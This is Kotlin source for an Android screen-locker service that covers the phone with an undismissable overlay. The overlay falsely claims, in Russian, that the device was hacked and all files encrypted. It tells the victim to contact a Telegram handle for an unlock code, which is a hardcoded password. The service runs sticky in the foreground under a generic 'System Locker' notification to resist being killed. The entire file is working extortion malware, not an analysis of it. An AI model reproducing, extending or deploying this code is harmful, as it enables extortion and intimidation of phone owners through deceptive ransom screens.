package com.system.locker

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.graphics.Color
import android.graphics.PixelFormat
import android.graphics.Typeface
import android.os.Build
import android.os.IBinder
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.LinearLayout
import android.widget.TextView

class LockService : Service() {

    private lateinit var wm: WindowManager
    private var view: View? = null
    private val PASSWORD = "981202"

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        wm = getSystemService(WINDOW_SERVICE) as WindowManager
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        // Запускаем как Foreground Service, чтобы система не убила
        startForeground(1, buildNotification())
        showLockScreen()
        return START_STICKY
    }

    private fun showLockScreen() {
        if (view != null) return // Уже показан

        val params = WindowManager.LayoutParams(
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.MATCH_PARENT,
            WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
            WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
            PixelFormat.OPAQUE
        ).apply {
            gravity = Gravity.TOP or Gravity.START
        }

        val root = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setBackgroundColor(Color.rgb(0, 0, 170))
            setPadding(50, 100, 50, 100)
            gravity = Gravity.CENTER
        }

        val tvText = TextView(this).apply {
            text = "Упс! Вы подверглись масштабной хакерской атаке.\n\n" +
                   "Ваш телефон заблокирован. Все файлы зашифрованы.\n" +
                   "Любые действия, связанные с попыткой обмануть систему,\n" +
                   "приведут к потере данных.\n\n" +
                   "Чтобы получить код разблокировки, напиши: @opka8 (Telegram)\n\n" +
                   "Введите код разблокировки:"
            setTextColor(Color.WHITE)
            textSize = 14f
            typeface = Typeface.MONOSPACE
        }

        val input = EditText(this).apply {
            setBackgroundColor(Color.WHITE)
            setTextColor(Color.BLACK)
            textSize = 18f
            typeface = Typeface.MONOSPACE
            setPadding(20, 10, 20, 10)
        }

        val btn = Button(this).apply {
            text = "Ввод"
            setBackgroundColor(Color.LTGRAY)
            setOnClickListener {
                if (input.text.toString() == PASSWORD) {
                    stopSelf()
                } else {
                    input.text.clear()
                    input.hint = "Неверный код!"
                }
            }
        }

        root.addView(tvText)
        root.addView(input)
        root.addView(btn)

        view = root
        wm.addView(view, params)
    }

    private fun buildNotification(): Notification {
        val ch = "locker_ch"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (nm.getNotificationChannel(ch) == null) {
                nm.createNotificationChannel(
                    NotificationChannel(ch, "System Locker", NotificationManager.IMPORTANCE_LOW)
                )
            }
        }
        val b = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
            Notification.Builder(this, ch)
        else
            @Suppress("DEPRECATION") Notification.Builder(this)

        return b.setContentTitle("System Locker")
            .setContentText("Экран заблокирован")
            .setSmallIcon(android.R.drawable.ic_menu_view)
            .build()
    }

    override fun onDestroy() {
        view?.let {
            try { wm.removeView(it) } catch (_: Exception) {}
        }
        view = null
        super.onDestroy()
    }
}
